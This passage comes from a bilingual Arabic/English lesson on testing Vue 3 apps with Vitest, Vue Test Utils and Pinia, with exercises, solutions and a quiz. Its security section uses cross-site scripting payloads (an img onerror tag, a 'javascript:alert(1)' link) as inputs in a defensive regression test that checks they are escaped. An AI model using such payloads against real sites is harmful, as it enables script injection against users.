          ar: "الاختبار غير المتزامن بـ `flushPromises` ومحاكاة حدود HTTP بنظافة",
          en: "Async component testing with `flushPromises` and clean HTTP boundary mocks",
        },
        paragraphs: {
          ar: [
            "عندما يجلب المكوّن بيانات من API في `onMounted()` أو عند نقر زر، لا يكفي استدعاء `nextTick()` وحده لأن `nextTick` ينتظر دورة تحديث Vue فقط ولا ينتظر سلسلة الـ `Promise` الناتجة عن `fetch()` و`response.json()`. هنا تأتي أهمية **`await flushPromises()`** التي تفرّغ طابور الـ Microtasks بالكامل حتى تنتهي المحاكاة وتُحدّث الواجهة.",
            "احرص دائمًا على اختبار **ثلاث حالات لكل طلب غير متزامن**: حالة التحميل المبدئية (`aria-busy=\"true\"` قبل `flushPromises`)، حالة النجاح بعرض البيانات، وحالة الخطأ (`500` أو انقطاع الشبكة) بعرض رسالة خطأ قابلة للوصول داخل `role=\"alert\"` مع إمكانية إعادة المحاولة. وأعِد كل المحاكيات إلى أصلها عبر `afterEach(() => vi.restoreAllMocks())`.",
          ],
          en: [
            "When a component fetches data in `onMounted()` or on button click, a single `nextTick()` is rarely enough because `fetch()` plus `response.json()` spans multiple microtask ticks. **`await flushPromises()`** drains all pending resolved Promises and Vue DOM flushes cleanly.",
            "Always cover **three states** for async flows: the loading indicator (asserted before `flushPromises()`), the populated success view, and the accessible error fallback (`role=\"alert\"`) when the server returns an error or network failure. Call `vi.restoreAllMocks()` in `afterEach` so spies never leak across tests.",
          ],
        },
        code: {
          language: "typescript",
          snippet: `// src/views/__tests__/CourseCatalogView.spec.ts
import { afterEach, describe, expect, it, vi } from "vitest";
import { flushPromises, mount } from "@vue/test-utils";
import CourseCatalogView from "@/views/CourseCatalogView.vue";

describe("CourseCatalogView", () => {
  afterEach(() => {
    vi.restoreAllMocks();
  });

  it("renders loading state then lists fetched courses", async () => {
    const fetchSpy = vi.spyOn(globalThis, "fetch").mockResolvedValueOnce(
      new Response(
        JSON.stringify([
          { slug: "vue-3", title: "Vue 3 Engineering" },
          { slug: "ts-strict", title: "Strict TypeScript" },
        ]),
        { status: 200, headers: { "Content-Type": "application/json" } },
      ),
    );

    const wrapper = mount(CourseCatalogView);

    // Assert immediate loading feedback before async fetch settles
    expect(wrapper.get('[role="status"]').text()).toContain("Loading");

    await flushPromises();

    expect(fetchSpy).toHaveBeenCalledWith("/api/v1/courses", expect.any(Object));
    const items = wrapper.findAll('[role="listitem"]');
    expect(items).toHaveLength(2);
    expect(items[0]?.text()).toContain("Vue 3 Engineering");
  });

  it("displays an accessible alert when the API returns 500", async () => {
    vi.spyOn(globalThis, "fetch").mockResolvedValueOnce(
      new Response("Internal Server Error", { status: 500 }),
    );

    const wrapper = mount(CourseCatalogView);
    await flushPromises();

    expect(wrapper.get('[role="alert"]').text()).toContain("Unable to load courses");
  });
});`,
          explanation: {
            ar: "يحاكي الاختبار حدود `fetch` باستخدام كائن `Response` قياسي، ويفحص حالة التحميل قبل `flushPromises()` ثم النجاح والخطأ `500` بعدها، مع تنظيف كامل في `afterEach`.",
            en: "Mocks the HTTP boundary with standard `Response` objects, verifies the pre-settlement `role=\"status\"` loading state, drains promises via `flushPromises()`, and covers both success and 500 error UI.",
          },
          expectedOutput:
            "Both async specs pass deterministically without real network calls or flaky `setTimeout` sleeps.",
        },
      },
      {
        title: {
          ar: "اختبار متاجر Pinia بعزل تام (`setActivePinia` و`createTestingPinia`)",
          en: "Isolated Pinia store testing (`setActivePinia` & `createTestingPinia`)",
        },
        paragraphs: {
          ar: [
            "ينقسم اختبار Pinia إلى مستويين متكاملين: الأول هو **اختبار وحدة المتجر نفسه** (Getters وActions) عبر استدعاء `setActivePinia(createPinia())` في `beforeEach`؛ بذلك يحصل كل اختبار على متجر نظيف تمامًا ولا تتأثر نتائج اختبار بما تركه الاختبار السابق.",
            "أما المستوى الثاني فهو **اختبار مكوّن يستهلك متجر Pinia** باستخدام `createTestingPinia({ createSpy: vi.fn, initialState: { ... } })` من حزمة `@pinia/testing` ضمن `global.plugins`. افتراضيًا يقوم `createTestingPinia` باستبدال جميع الـ actions بدوال تجسس (`stubActions: true`) كي تتحقق من أن النقر على الزر استدعى `cart.addItem(id)` دون تشغيل آثار جانبية حقيقية؛ ويمكنك تمرير `stubActions: false` متى أردت اختبار التدفق التكاملي الحقيقي للمتجر مع المكوّن.",
          ],
          en: [
            "Pinia testing spans two complementary layers. First, **unit-test stores directly** by calling `setActivePinia(createPinia())` inside `beforeEach`, guaranteeing every test starts from pristine initial state with zero cross-test contamination.",
            "Second, **test store-connected components** by passing `createTestingPinia({ createSpy: vi.fn, initialState: { ... } })` from `@pinia/testing` into `global.plugins`. By default `stubActions: true` spies on actions so you can assert that clicking a button invokes `store.enroll('vue-3')` cleanly; pass `stubActions: false` when you want an integration test exercising real store mutations.",
          ],
        },
        code: {
          language: "typescript",
          snippet: `// src/stores/__tests__/progress.spec.ts
import { beforeEach, describe, expect, it, vi } from "vitest";
import { createPinia, setActivePinia } from "pinia";
import { mount } from "@vue/test-utils";
import { createTestingPinia } from "@pinia/testing";
import { useProgressStore } from "@/stores/progress";
import LessonCompleteButton from "@/components/LessonCompleteButton.vue";

describe("useProgressStore (unit)", () => {
  beforeEach(() => {
    // Fresh Pinia instance per test eliminates cross-test state leakage
    setActivePinia(createPinia());
  });

  it("computes completion percentage accurately without duplicates", () => {
    const store = useProgressStore();
    store.totalLessons = 4;

    store.markCompleted("lesson-1");
    store.markCompleted("lesson-1"); // idempotent
    store.markCompleted("lesson-2");

    expect(store.completedSlugs).toEqual(["lesson-1", "lesson-2"]);
    expect(store.completionPercent).toBe(50);
  });
});

describe("LessonCompleteButton (with createTestingPinia)", () => {
  it("invokes store.markCompleted when user clicks complete", async () => {
    const wrapper = mount(LessonCompleteButton, {
      props: { lessonSlug: "vue-testing-vitest-test-utils" },
      global: {
        plugins: [
          createTestingPinia({
            createSpy: vi.fn,
            initialState: {
              progress: { totalLessons: 4, completedSlugs: [] },
            },
          }),
        ],
      },
    });

    const store = useProgressStore();
    await wrapper.get('button[type="button"]').trigger("click");

    expect(store.markCompleted).toHaveBeenCalledTimes(1);
    expect(store.markCompleted).toHaveBeenCalledWith("vue-testing-vitest-test-utils");
  });
});`,
          explanation: {
            ar: "يوضح المثال النمطين معًا: اختبار وحدة مستقل للمتجر باستخدام `setActivePinia(createPinia())`، واختبار مكوّن متكامل عبر `createTestingPinia` مع حالة ابتدائية مهيّأة وتجسس على استدعاء الـ action.",
            en: "Demonstrates both isolated store unit testing with `setActivePinia(createPinia())` and component integration testing with `createTestingPinia` preloaded state and action spies.",
          },
          expectedOutput:
            "Unit and component specs pass independently regardless of execution order (`vitest --sequence.shuffle`).",
        },
        table: {
          title: {
            ar: "خريطة اختيار أداة الاختبار المناسبة في تطبيقات Vue 3",
            en: "Choosing the right testing strategy across Vue 3 layers",
          },
          headers: {
            ar: ["الطبقة المستهدفة", "الأدوات الموصى بها", "ما الذي نؤكّده (Assertions)", "ما يجب تجنّبه"],
            en: ["Target layer", "Recommended tools", "What to assert", "What to avoid"],
          },
          rows: [
            {
              cellsAr: [
                "دوال نقية وComposables بدون DOM",
                "Vitest فقط",
                "القيم المرجَعة، التفاعلية عبر `computed`/`watch`، حالات الحافة",
                "تركيب DOM كامل لدالة حسابية نقية",
              ],
              cellsEn: [
                "Pure utils & non-DOM composables",
                "Vitest only",
                "Return values, reactive `computed`/`watch` transitions, edge cases",
                "Mounting a full DOM wrapper for pure logic",
              ],
            },
            {
              cellsAr: [
                "مكوّنات الواجهة والنماذج",
                "Vitest + `@vue/test-utils` (`mount`)",
                "النص المرئي، أدوار ARIA، `emitted()`، حالات التحميل والخطأ",
                "قراءة `wrapper.vm` الداخلي أو اختيار العناصر بأصناف Tailwind/CSS",
              ],
              cellsEn: [
                "UI components & forms",
                "Vitest + `@vue/test-utils` (`mount`)",
                "Visible text, ARIA roles, `emitted()`, loading/error UI",
                "Asserting private `wrapper.vm` fields or fragile CSS class names",
              ],
            },
            {
              cellsAr: [
                "متاجر Pinia",
                "Vitest + `setActivePinia` / `@pinia/testing`",
                "تحديثات الحالة، الـ Getters المشتقة، استدعاء الـ Actions",
                "مشاركة مثيل Pinia واحد بين عدة اختبارات",
              ],
              cellsEn: [
                "Pinia stores",
                "Vitest + `setActivePinia` / `@pinia/testing`",
                "State transitions, derived getters, action invocations",
                "Sharing one Pinia instance across multiple tests",
              ],
            },
            {
              cellsAr: [
                "حدود الشبكة (HTTP APIs)",
                "`vi.spyOn(fetch)` أو MSW",
                "الرابط والمعاملات المُرسلة، سلوك الواجهة مع `200`/`401`/`500`",
                "إرسال طلبات حقيقية إلى خادم خارجي أثناء اختبارات الوحدة",
              ],
              cellsEn: [
                "HTTP boundaries",
                "`vi.spyOn(fetch)` or MSW",
                "Request URL/payload, UI handling of `200`/`401`/`500`",
                "Hitting live remote servers inside unit/component tests",
              ],
            },
            {
              cellsAr: [
                "تدفقات حرجة كاملة (تسجيل دخول / دفع)",
                "Playwright (E2E)",
                "التنقل الفعلي في متصفح حقيقي والتكامل مع الـ API",
                "استبدال كل اختبارات الوحدة بـ E2E البطيء",
              ],
              cellsEn: [
                "Critical end-to-end user journeys",
                "Playwright (E2E)",
                "Real browser navigation, cookies, and full-stack flows",
                "Replacing fast unit/component tests with slow E2E suites",
              ],
            },
          ],
        },
      },
      {
        title: {
          ar: "اختبار خصائص الوصولية والأمان ومراعاة نظافة بيانات الاختبار",
          en: "Testing accessibility, security regressions, and keeping fixtures secret-free",
        },
        paragraphs: {
          ar: [
            "يمكن لاختبارات المكوّنات أن تحميك أيضًا من تراجعات أمنية خطيرة (Security Regressions): مثل كتابة اختبار يؤكد أن تمرير نص يحتوي على `<img src=x onerror=alert(1)>` في حقل التعليق يُعرض كنص عادي مُهرَّب ولا يُنشئ عنصر `<img>` فعليًا في الـ DOM، أو أن تمرير رابط `javascript:alert(1)` يُرفض ويُستبدل بـ `#` أو يُحجَب.",
            "ولضمان اختبار Composables التي تعتمد على دورة حياة Vue (`onMounted` و`onUnmounted`) بنظافة، غلّفها داخل مكوّن مضيف صغير (`defineComponent`) أثناء الاختبار، واستدعِ `wrapper.unmount()` لتتأكد من تحرير المستمعين وعدم بقاء أي تسريب.",
          ],
          en: [
            "Component tests are also an excellent guardrail against security regressions: write explicit specs asserting that rendering `<img src=x onerror=alert(1)>` produces escaped text with zero injected `<img>` elements, or that passing `javascript:alert(1)` into a link component is blocked cleanly.",
            "When testing lifecycle-dependent composables (`onMounted`, `onUnmounted`), mount them inside a minimal host component with `defineComponent` and call `wrapper.unmount()` to verify that event listeners and timers are properly torn down.",
          ],
        },
        code: {
          language: "typescript",
          snippet: `// src/components/__tests__/SafeCommentCard.spec.ts
import { describe, expect, it } from "vitest";
import { mount } from "@vue/test-utils";
import SafeCommentCard from "@/components/SafeCommentCard.vue";

describe("SafeCommentCard security & accessibility invariants", () => {
  it("escapes HTML payloads instead of injecting executable DOM elements", () => {
    const xssPayload = '<img src="x" onerror="window.__xss = true" />Hello';

    const wrapper = mount(SafeCommentCard, {
      props: {
        authorName: "Learner Demo",
        body: xssPayload,
        profileUrl: "javascript:alert(1)",
      },
    });

    // Must NOT create any injected <img> element
    expect(wrapper.find("img").exists()).toBe(false);
    // Payload is rendered inertly as literal text
    expect(wrapper.text()).toContain("<img");
    // Unsafe javascript: scheme is neutralized and not rendered as href
    const link = wrapper.find("a");
    if (link.exists()) {
      expect(link.attributes("href")).not.toMatch(/^javascript:/i);
    }
  });
});`,
          explanation: {
            ar: "يحمي هذا الاختبار المكوّن من أي تعديل مستقبلي قد يُدخل `v-html` غير آمن أو يمرّر رابط `javascript:` دون تحقق.",
            en: "Guards against future regressions introducing unsafe `v-html` or unvalidated `javascript:` URLs by asserting directly on the rendered DOM.",
          },
          expectedOutput:
            "Spec passes by confirming zero injected `<img>` nodes and zero `javascript:` `href` attributes.",
        },
        callout: {
          kind: "security",
          title: {
            ar: "قاعدة أمنية في الاختبارات: لا أسرار ولا بيانات حقيقية في ملفات الاختبار والـ CI",
            en: "Testing security rule: never place real secrets or user PII in fixtures, snapshots, or CI logs",
          },
          body: {
            ar: "لا تضع أبدًا مفاتيح API حقيقية أو كلمات مرور أو رموز JWT إنتاجية أو بيانات مستخدمين حقيقية (PII) داخل ملفات `*.spec.ts` أو لقطات Snapshot أو ملفات `.env.test` المحفوظة في Git؛ استخدم دائمًا بيانات اصطناعية صريحة مثل `student@example.edu` و`test-only-placeholder`. كما أن نجاح اختبارات مكوّنات الواجهة لا يُغني أبدًا عن كتابة اختبارات تفويض وأمان مستقلة على الخادم (Backend API Authorization Tests).",
            en: "Never commit real API keys, production tokens, passwords, or real user PII inside `*.spec.ts` files, snapshots, or tracked `.env.test` files—always use synthetic placeholders like `student@example.edu`. Also remember that passing frontend component tests verify UI behavior only and never replace server-side authentication and authorization tests.",
          },
        },
      },
    ],
    pitfalls: [
      {
        kind: "warning",
        title: {
          ar: "نسيان `await` قبل `trigger()` أو `setValue()` أو `flushPromises()`",
          en: "Forgetting `await` on `trigger()`, `setValue()`, or `flushPromises()`",
        },
        body: {
          ar: "تُجمِّع Vue تحديثات الـ DOM في Microtask غير متزامن؛ فإذا كتبت `wrapper.get('button').trigger('click')` بدون `await` وفحصت الـ DOM في السطر التالي مباشرةً، سيفشل الاختبار بقراءة الحالة القديمة. ضع `await` دائمًا قبل كل تفاعل DOM واستخدم `await flushPromises()` بعد أي عملية جلب غير متزامنة.",
          en: "Vue flushes DOM updates asynchronously in a microtask. Calling `wrapper.get('button').trigger('click')` without `await` inspects stale DOM on the next line. Always `await` DOM interactions and call `await flushPromises()` after async data fetching.",
        },
      },
      {
        kind: "warning",
        title: {
          ar: "اختبار تفاصيل التنفيذ الداخلية (`wrapper.vm`) والـ Snapshots العملاقة",
          en: "Asserting private `wrapper.vm` internals or sprawling whole-page snapshots",
        },
        body: {
          ar: "كتابة `expect(wrapper.vm.isOpen).toBe(true)` تربط الاختبار باسم متغير داخلي؛ إذا أعدت تسميته إلى `modalVisible` ينهار الاختبار رغم أن الميزة تعمل، وعلى العكس قد ينجح الاختبار بينما الـ `<template>` مكسور ولا يعرض شيئًا! اختبر دائمًا النتيجة المرئية في الـ DOM والأحداث المنبعثة، وتجنّب Snapshots الضخمة التي يحدّثها المطورون تلقائيًا بـ `-u` دون مراجعة.",
          en: "Asserting `wrapper.vm.isOpen` breaks whenever you rename an internal ref and can still pass even if the `<template>` fails to render the modal. Assert visible DOM semantics and emitted events instead, and avoid giant blind snapshots that get rubber-stamped with `-u`.",
        },
      },
    ],
    exercises: [
      {
        title: {
          ar: "تمرين 1: كتابة اختبار شامل لمكوّن بحث غير متزامن باستخدام `flushPromises`",
          en: "Exercise 1: Write an async Vitest suite for a search component using `flushPromises`",
        },
        prompt: {
          ar: "اكتب ملف اختبار `CourseSearch.spec.ts` لمكوّن `CourseSearch.vue` يقبل كتابة استعلام في حقل `input[type=\"search\"]`، وعند إرسال النموذج يطلب `GET /api/v1/courses?q=<query>`، ويعرض النتائج داخل قائمة `role=\"listitem\"` أو رسالة `No results found` عند المصفوفة الفارغة، أو تنبيه `role=\"alert\"` عند فشل الطلب.",
          en: "Author `CourseSearch.spec.ts` for `CourseSearch.vue`, which takes a query in `input[type=\"search\"]`, calls `GET /api/v1/courses?q=<query>` on submit, renders `role=\"listitem\"` entries, shows `No results found` on an empty array, and shows a `role=\"alert\"` message on HTTP failure.",
        },
        requirements: {
          ar: [
            "حاكِ `globalThis.fetch` باستخدام `vi.spyOn` وأعِد تهيئة المحاكيات في `afterEach`.",
            "استخدم `await flushPromises()` قبل فحص النتائج غير المتزامنة.",
            "غطِّ ثلاث حالات: وجود نتائج، قائمة فارغة، وخطأ خادم `503`.",
          ],
          en: [
            "Mock `globalThis.fetch` via `vi.spyOn` and clean up with `vi.restoreAllMocks()` in `afterEach`.",
            "Use `await flushPromises()` before asserting resolved DOM state.",
            "Cover three cases: matched results, empty results, and a `503` server error.",
          ],
        },
        hint: {
          ar: "تأكد من تمرير `encodeURIComponent` عند التحقق من رابط الطلب، واختبر `wrapper.findAll('[role=\"listitem\"]')` للتأكد من عدم وجود عناصر عند النتيجة الفارغة.",
          en: "Verify the requested URL query parameter cleanly and assert `wrapper.findAll('[role=\"listitem\"]')` has length 0 on empty results.",
        },
        solution: {
          language: "typescript",
          code: `import { afterEach, describe, expect, it, vi } from "vitest";
import { flushPromises, mount } from "@vue/test-utils";
import CourseSearch from "@/components/CourseSearch.vue";

describe("CourseSearch", () => {
  afterEach(() => {
    vi.restoreAllMocks();
  });

  it("renders matching courses returned by the API", async () => {
    const fetchSpy = vi.spyOn(globalThis, "fetch").mockResolvedValueOnce(
      new Response(JSON.stringify([{ slug: "vue-ssr", title: "Vue SSR Guide" }]), {
        status: 200,
        headers: { "Content-Type": "application/json" },
      }),
    );

    const wrapper = mount(CourseSearch);
    await wrapper.get('input[type="search"]').setValue("ssr");
    await wrapper.get("form").trigger("submit");
    await flushPromises();

    expect(fetchSpy).toHaveBeenCalledWith(
      "/api/v1/courses?q=ssr",
      expect.any(Object),
    );
    expect(wrapper.findAll('[role="listitem"]')).toHaveLength(1);
    expect(wrapper.text()).toContain("Vue SSR Guide");
  });

  it("shows empty state text when no courses match", async () => {
    vi.spyOn(globalThis, "fetch").mockResolvedValueOnce(
      new Response(JSON.stringify([]), {
        status: 200,
        headers: { "Content-Type": "application/json" },
      }),
    );

    const wrapper = mount(CourseSearch);
    await wrapper.get('input[type="search"]').setValue("unknown");
    await wrapper.get("form").trigger("submit");
    await flushPromises();

    expect(wrapper.findAll('[role="listitem"]')).toHaveLength(0);
    expect(wrapper.text()).toContain("No results found");
  });

  it("displays an accessible alert when the server returns 503", async () => {
    vi.spyOn(globalThis, "fetch").mockResolvedValueOnce(
      new Response("Service Unavailable", { status: 503 }),
    );

    const wrapper = mount(CourseSearch);
    await wrapper.get('input[type="search"]').setValue("vue");
    await wrapper.get("form").trigger("submit");
    await flushPromises();

    expect(wrapper.get('[role="alert"]').text()).toBeTruthy();
  });
});`,
          explanation: {
            ar: "يغطي الاختبار جميع مسارات السلوك المرئي للمكوّن مع عزل تام للشبكة والـ DOM عبر `vi.restoreAllMocks()` و`flushPromises()`.",
            en: "Exercises matched, empty, and 503 error user flows deterministically with strict HTTP boundary mocking and clean mock teardown.",
          },
        },
      },
      {
        title: {
          ar: "تمرين 2: اختبار متجر Pinia معزول لإدارة سلة الدورات",
          en: "Exercise 2: Write isolated unit tests for a Pinia course-cart store",
        },
        prompt: {
          ar: "لديك متجر `useCartStore` يحتوي على `items`، وgetter باسم `totalCents`، وإجراءين `addCourse(course)` (لا يكرّر نفس `slug`) و`removeCourse(slug)`. اكتب ملف اختبار Vitest يتحقق من عدم تداخل الحالة بين الاختبارات، ومن عدم تكرار الدورات، وحساب المجموع بدقة، وتصفير السلة عند الحذف.",
          en: "Given `useCartStore` with `items`, a `totalCents` getter, and `addCourse(course)` (deduplicating by `slug`) plus `removeCourse(slug)`, write a Vitest unit test file verifying isolation across tests, deduplication, total calculation, and removal.",
        },
        requirements: {
          ar: [
            "استدعِ `setActivePinia(createPinia())` داخل `beforeEach`.",
            "اختبر إضافة دورتين مختلفتين ثم محاولة تكرار إحداهما والتأكد من بقاء العدد 2.",
            "اختبر إزالة دورة والتحقق من تحديث `totalCents`.",
          ],
          en: [
            "Call `setActivePinia(createPinia())` inside `beforeEach`.",
            "Test adding two courses, re-adding a duplicate slug, and asserting item count stays 2.",
            "Test removing a course and asserting `totalCents` updates accurately.",
          ],
        },
        hint: {
          ar: "للتأكد من العزل الحقيقي، اجعل الاختبار الثاني يفترض أن `store.items` فارغ تمامًا في بدايته دون استدعاء أي دالة مسح يدوية.",
          en: "Assert `expect(store.items).toHaveLength(0)` at the start of the second test to prove `beforeEach` completely isolates Pinia state.",
        },
        solution: {
          language: "typescript",
          code: `import { beforeEach, describe, expect, it } from "vitest";
import { createPinia, setActivePinia } from "pinia";
import { useCartStore } from "@/stores/cart";

describe("useCartStore", () => {
  beforeEach(() => {
    setActivePinia(createPinia());
  });

  it("adds unique courses and calculates totalCents", () => {
    const cart = useCartStore();
    cart.addCourse({ slug: "vue-core", title: "Vue Core", priceCents: 4900 });
    cart.addCourse({ slug: "vue-core", title: "Vue Core", priceCents: 4900 });
    cart.addCourse({ slug: "pinia-pro", title: "Pinia Pro", priceCents: 3500 });

    expect(cart.items).toHaveLength(2);
    expect(cart.totalCents).toBe(8400);
  });

  it("starts isolated and removes a course cleanly", () => {
    const cart = useCartStore();
    expect(cart.items).toHaveLength(0);

    cart.addCourse({ slug: "vue-core", title: "Vue Core", priceCents: 4900 });
    cart.removeCourse("vue-core");

    expect(cart.items).toHaveLength(0);
    expect(cart.totalCents).toBe(0);
  });
});`,
          explanation: {
            ar: "يضمن `setActivePinia(createPinia())` في `beforeEach` أن كل اختبار يعمل على متجر جديد كليًا، مما يمنع الأعطال العشوائية المعتمدة على ترتيب التشغيل.",
            en: "`setActivePinia(createPinia())` in `beforeEach` gives every test an isolated store instance so tests pass in any execution order.",
          },
        },
      },
    ],
    takeawaysAr: [
      "استخدم `Vitest` و`@vue/test-utils` مع `mount()` لسرعة التنفيذ وتوافقها المباشر مع إعدادات Vite وTypeScript.",
      "اختبر السلوك المرئي للمستخدم (أدوار ARIA والتسميات والنصوص و`emitted()`) ولا تختبر المتغيرات الخاصة داخل `wrapper.vm`.",
      "انتظر دائمًا تفاعلات الـ DOM بـ `await` واستخدم `await flushPromises()` لإتمام الـ Promises والطلبات غير المتزامنة قبل التحقق.",
      "اعزل متاجر Pinia بـ `setActivePinia(createPinia())` أو `createTestingPinia` ونظّف المحاكيات بـ `vi.restoreAllMocks()` في كل اختبار.",
      "حاكِ حدود الـ HTTP بنظافة واختبر حالات التحميل والنجاح والخطأ، ولا تضع أي أسرار أو بيانات حقيقية في ملفات الاختبار.",
    ],
    takeawaysEn: [
      "Pair `Vitest` with `@vue/test-utils` `mount()` for fast, Vite-native Vue 3 component testing.",
      "Assert user-visible behavior, accessible ARIA roles, and `emitted()` payloads rather than private `wrapper.vm` internals.",
      "Always `await` DOM triggers and use `await flushPromises()` to synchronize async network and DOM updates.",
      "Isolate Pinia via `setActivePinia(createPinia())` or `createTestingPinia` and call `vi.restoreAllMocks()` after every test.",
      "Mock at the HTTP boundary across loading/success/error states, and keep real secrets and PII out of test fixtures.",
    ],
    glossary: [
      {
        term: "`mount()` (Vue Test Utils)",
        definition: {
          ar: "دالة تركّب مكوّن Vue مع أبنائه في بيئة DOM افتراضية وتُرجع كائن `VueWrapper` للتفاعل وفحص المخرجات.",
          en: "Mounts a Vue component and its child tree into a simulated DOM and returns a `VueWrapper` for interaction and assertions.",
        },
      },
      {
        term: "`flushPromises()`",
        definition: {
          ar: "دالة مساعدة تنتظر تفريغ جميع الـ Promises المُعلّقة وتحديثات DOM الناتجة عنها قبل تنفيذ عبارات `expect`.",
          en: "A test helper that drains all pending resolved Promises and queued Vue DOM updates before assertions execute.",
        },
      },
      {
        term: "`wrapper.emitted()`",
        definition: {
          ar: "دالة تُرجع سجلًا بالأحداث التي أطلقها المكوّن مع معاملات كل استدعاء للتحقق من عقده العام مع الأب.",
          en: "Returns a record of custom events emitted by the component along with the argument tuples for each emission.",
        },
      },
      {
        term: "`createTestingPinia`",
        definition: {
          ar: "إضافة من `@pinia/testing` تنشئ متجر Pinia مخصّصًا للاختبار مع إمكانية تهيئة الحالة الابتدائية والتجسس على الـ Actions.",
          en: "A `@pinia/testing` plugin that provides a test-scoped Pinia instance with preloaded state and automatic action spies.",
        },
      },
      {
        term: "HTTP Boundary Mocking",
        definition: {
          ar: "عزل الاختبارات عبر محاكاة طبقة الاتصال بالشبكة (`fetch` أو عميل API أو MSW) بدل محاكاة تفاصيل المكوّن الداخلية أو ضرب خوادم حقيقية.",
          en: "Intercepting requests at the network edge (`fetch`, API client, or MSW) so component logic runs realistically without live network calls.",
        },
      },
    ],
    playgroundMode: "readonly",
    code: `// Complete Vitest + Vue Test Utils reference test suite
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { createPinia, setActivePinia } from "pinia";
import { flushPromises, mount } from "@vue/test-utils";
import CourseEnrollPanel from "@/components/CourseEnrollPanel.vue";

describe("CourseEnrollPanel", () => {
  beforeEach(() => {
    setActivePinia(createPinia());
  });

  afterEach(() => {
    vi.restoreAllMocks();
  });

  it("submits enrollment, awaits async response, and emits enrolled", async () => {
    const fetchSpy = vi.spyOn(globalThis, "fetch").mockResolvedValueOnce(
      new Response(JSON.stringify({ status: "enrolled" }), {
        status: 201,
        headers: { "Content-Type": "application/json" },
      }),
    );

    const wrapper = mount(CourseEnrollPanel, {
      props: { courseSlug: "vue-3-architecture" },
    });

    await wrapper.get('button[type="button"]').trigger("click");
    await flushPromises();

    expect(fetchSpy).toHaveBeenCalledTimes(1);
    expect(wrapper.get('[role="status"]').text()).toContain("Enrolled");
    expect(wrapper.emitted("enrolled")?.[0]).toEqual(["vue-3-architecture"]);
  });

  it("surfaces accessible error feedback on 403 Forbidden", async () => {
    vi.spyOn(globalThis, "fetch").mockResolvedValueOnce(
      new Response(JSON.stringify({ detail: "Forbidden" }), { status: 403 }),
    );

    const wrapper = mount(CourseEnrollPanel, {
      props: { courseSlug: "vue-3-architecture" },
    });

    await wrapper.get('button[type="button"]').trigger("click");
    await flushPromises();

    expect(wrapper.get('[role="alert"]').text()).toContain("not authorized");
    expect(wrapper.emitted("enrolled")).toBeUndefined();
  });
});`,
    quiz: [
      {
        questionAr:
          "لماذا يُنصح بتجنب كتابة اختبارات تعتمد على قراءة المتغيرات الداخلية عبر `wrapper.vm.internalCount`؟",
        questionEn:
          "Why should component tests avoid asserting internal state via `wrapper.vm.internalCount`?",
        optionsAr: [
          "لأن Vitest لا يدعم قراءة كائنات TypeScript",
          "لأن ذلك يربط الاختبار بتفاصيل التنفيذ الداخلية الهشّة فينكسر مع إعادة الهيكلة، ولا يتحقق من أن القالب يعرض النتيجة فعليًا للمستخدم",
          "لأن `wrapper.vm` يعمل فقط في اختبارات E2E بـ Playwright",
          "لأن قراءة `wrapper.vm` تعطل نظام التفاعلية في Vue 3",
        ],
        optionsEn: [
          "Because Vitest cannot inspect TypeScript objects",
          "It couples tests to brittle internal implementation details that break on refactors and does not verify what the user actually sees in the DOM",
          "Because `wrapper.vm` is only available in Playwright E2E tests",
          "Because reading `wrapper.vm` disables Vue 3 reactivity",
        ],
        answer: 1,
        explanationAr:
          "اختبار العقد العام (الـ DOM المرئي والأدوار الدلالية والأحداث المنبعثة `emitted()`) يجعل الاختبارات صامدة أمام إعادة الهيكلة وتتحقق من تجربة المستخدم الحقيقية.",
        explanationEn:
          "Asserting public behavior (rendered DOM, ARIA roles, and `emitted()`) survives internal refactors while proving the template actually works for users.",
      },
      {
        questionAr:
          "متى تحتاج إلى `await flushPromises()` بدل الاكتفاء بـ `await nextTick()` في اختبار مكوّن Vue؟",
        questionEn:
          "When is `await flushPromises()` required instead of a single `await nextTick()` in a Vue component test?",
        optionsAr: [
          "عند اختبار مكوّن ساكن لا يحتوي على أي أحداث",
          "عندما ينفّذ المكوّن سلسلة عمليات غير متزامنة مثل `fetch()` و`response.json()` قبل تحديث الحالة وإعادة التصيير",
          "عند الرغبة في تخطي اختبار معيّن مؤقتًا",
          "عندما يكون المكوّن مكتوبًا بـ Options API فقط",
        ],
        optionsEn: [
          "When testing a purely static component with no events",
          "When the component awaits multi-step async operations such as `fetch()` and `response.json()` before updating state and re-rendering",
          "When temporarily skipping a test case",
          "Only when testing legacy Options API components",
        ],
        answer: 1,
        explanationAr:
          "`nextTick()` ينتظر دورة تحديث Vue واحدة فقط، أما `flushPromises()` فيفرّغ جميع الـ Promises المُنجزة (مثل `fetch` ثم `json()`) وتحديثات الـ DOM المترتبة عليها.",
        explanationEn:
          "`nextTick()` waits for one Vue DOM flush, whereas `flushPromises()` drains multi-step resolved Promises (`fetch` -> `json()`) and the subsequent DOM render.",
      },
      {
        questionAr:
          "ما الغرض من استدعاء `setActivePinia(createPinia())` داخل `beforeEach` في اختبارات وحدة متاجر Pinia؟",
        questionEn:
          "What is the purpose of calling `setActivePinia(createPinia())` inside `beforeEach` when unit-testing Pinia stores?",
        optionsAr: [
          "مشاركة نفس البيانات بين كل الاختبارات لتسريعها",
          "ضمان إنشاء مثيل Pinia جديد ومعزول لكل اختبار لمنع تسرّب الحالة من اختبار إلى آخر",
          "تفعيل التخزين الدائم للمتجر في `localStorage`",
          "تعطيل فحص الأنواع أثناء التشغيل",
        ],
        optionsEn: [
          "Sharing state across tests to make the suite run faster",
          "Creating a fresh, isolated Pinia instance for every test so state mutations never leak between tests",
          "Persisting store state automatically to `localStorage`",
          "Disabling TypeScript type checking during tests",
        ],
        answer: 1,
        explanationAr:
          "العزل التام عبر مثيل Pinia جديد في `beforeEach` يمنع تلوّث الاختبارات ويضمن نجاح المجموعة بأي ترتيب تشغيل.",
        explanationEn:
          "Allocating a fresh Pinia instance per test eliminates cross-test state contamination and keeps the suite order-independent.",
      },
      {
        questionAr:
          "ما الممارسة الأمنية الصحيحة عند إعداد بيانات الاختبار (Test Fixtures) والـ Snapshots لمكوّنات تعتمد على المصادقة؟",
        questionEn:
          "What is the correct security practice for test fixtures and snapshots on auth-related Vue components?",
        optionsAr: [
          "نسخ رمز JWT حقيقي من حساب مطوّر لجعله واقعيًا في الاختبار",
          "حفظ مفتاح API الإنتاجي في ملف `.env.test` داخل Git لتشغيله في CI",
          "استخدام بيانات اصطناعية وهمية بالكامل دون أي أسرار أو بيانات شخصية حقيقية، مع اختبار التفويض الحقيقي على الخادم أيضًا",
          "تعطيل اختبارات حالات الخطأ `401` و`403` لأنها تخص الخادم فقط",
